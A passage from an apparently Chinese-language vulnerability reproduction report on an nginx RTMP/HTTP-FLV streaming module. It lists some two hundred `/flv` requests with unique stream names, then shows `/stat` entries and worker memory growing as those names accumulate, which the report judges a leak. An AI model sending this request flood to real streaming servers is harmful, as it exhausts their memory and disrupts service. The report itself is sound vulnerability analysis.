  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_a162`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_a163`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_a164`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_a165`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_a166`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_a167`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_a169`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_a168`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_a170`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_a171`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_a172`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_a173`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_a174`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_a175`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_a176`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_a177`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_a179`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_a178`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_a180`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_a182`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_a181`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_a183`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_a184`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_a185`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_a187`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_a188`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_a186`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_a189`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_a190`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_a191`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_a193`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_a192`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_a195`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_a194`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_a196`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_a197`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_a198`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_a199`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_b001`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_b003`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_b000`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_b004`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_b006`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_b002`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_b005`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_b007`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_b008`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_b010`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_b009`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_b011`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_b012`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_b013`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_b015`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_b014`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_b016`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_b017`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_b020`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_b021`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_b019`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_b018`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_b023`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_b022`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_b024`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_b025`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_b027`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_b026`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_b028`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_b029`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_b030`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_b031`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_b033`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_b034`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_b035`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_b032`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_b037`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_b036`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_b038`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_b039`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_b040`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_b042`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_b041`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_b043`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_b044`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_b046`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_b045`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_b047`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_b048`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_b049`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_b050`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_b053`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_b052`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_b051`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_b054`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_b055`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_b056`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_b057`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_b059`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_b058`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_b060`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_b061`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_b062`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_b063`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_b064`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_b065`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_b066`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_b067`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_b068`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_b069`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_b070`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_b071`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_b072`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_b073`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_b075`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_b074`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_b076`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_b077`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_b079`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_b078`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_b080`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_b082`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_b081`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_b083`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_b084`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_b085`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_b086`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_b087`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_b089`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_b090`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_b088`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_b091`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_b092`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_b093`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_b094`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_b095`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_b097`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_b096`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_b098`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_b099`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_b100`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_b101`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_b102`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_b103`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_b107`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_b109`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_b108`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_b104`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_b106`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_b105`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_b110`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_b111`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_b112`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_b113`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_b114`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_b115`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_b116`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_b117`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_b118`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_b119`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_b120`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_b121`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_b122`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_b123`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_b124`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_b125`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_b126`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_b127`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_b128`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_b129`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_b131`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_b133`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_b130`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_b132`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_b134`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_b135`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_b137`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_b136`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_b138`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_b139`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_b141`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_b140`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_b142`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_b143`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_b144`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_b145`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_b146`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_b147`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_b148`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_b149`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_b150`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_b151`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_b153`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_b152`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_b154`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_b155`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_b157`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_b156`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_b158`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_b159`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_b160`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_b161`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_b162`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_b163`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_b164`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_b165`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_b166`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_b167`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_b168`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_b170`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_b169`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_b172`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_b171`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_b173`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_b174`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_b175`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_b176`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_b177`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_b178`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_b179`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_b180`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_b181`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_b182`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_b183`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_b184`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_b185`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_b186`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_b188`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_b189`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_b187`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_b190`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_b191`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_b192`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_b193`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_b194`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_b195`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_b196`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_b198`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_b197`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_b199`（全量请求见 `关键步骤 HTTP 报文`）
  - 无 HTTP 响应的 `/flv` 长连接由 PoC 在 ~80 ms 后主动断开；计数/内存观察走容器内 `127.0.0.1:8888/stat` 与 `/proc/<pid>/status`（见 §5.2）

### 5.2 关键观测（容器侧复核）

- `/stat`（容器内 `wget -qO- http://127.0.0.1:8888/stat`，本轮 `repro-verify` 运行）：
  `<stream>` 条目数 0 → 1（同名 100 次，仅首个名字新增 1 条）→ 1（同名再 100 次，
  不变）→ 201（唯一 200）→ 401（唯一 200）。每个泄漏条目形如
  `<name>leak_…</name> … <nclients>0</nclients>`，**所有连接关闭 0.5 s 后仍然存在**
  （这些名字此后没有再被访问）。
- worker `VmRSS`（同一运行）：400 个唯一名字前后 15356 kB → 15516 kB（**+160 kB**）。
  重复同名的基线会收敛到 0（对照不增长），唯一名字线性增长。
  （1000 个唯一名字 +332/+404 kB、1000 次同名对照 +8/+0 kB 的大样本消融是在同源代码的
  ENC1 环境上做的；ENC2 本轮未重测。）
- 这些数字对应 §1 的根因：`/stat` 列出的是 live 模块的 `lacf->streams[]`，
  正常空 stream 应被 `ngx_rtmp_live_close_stream()` 摘掉，而这里没有。

### 5.3 判定

- 唯一名字批次：每请求恰好新增 1 个持久 stream 条目（+200、+200），
  连接关闭后不消失 → 泄漏。
- 同名对照：请求数相同但无新增 → 排除"请求本身/日志/连接池导致 RSS 上涨"。
- worker RSS 随唯一名字请求线性上行。

## 6. 对照与判定标准

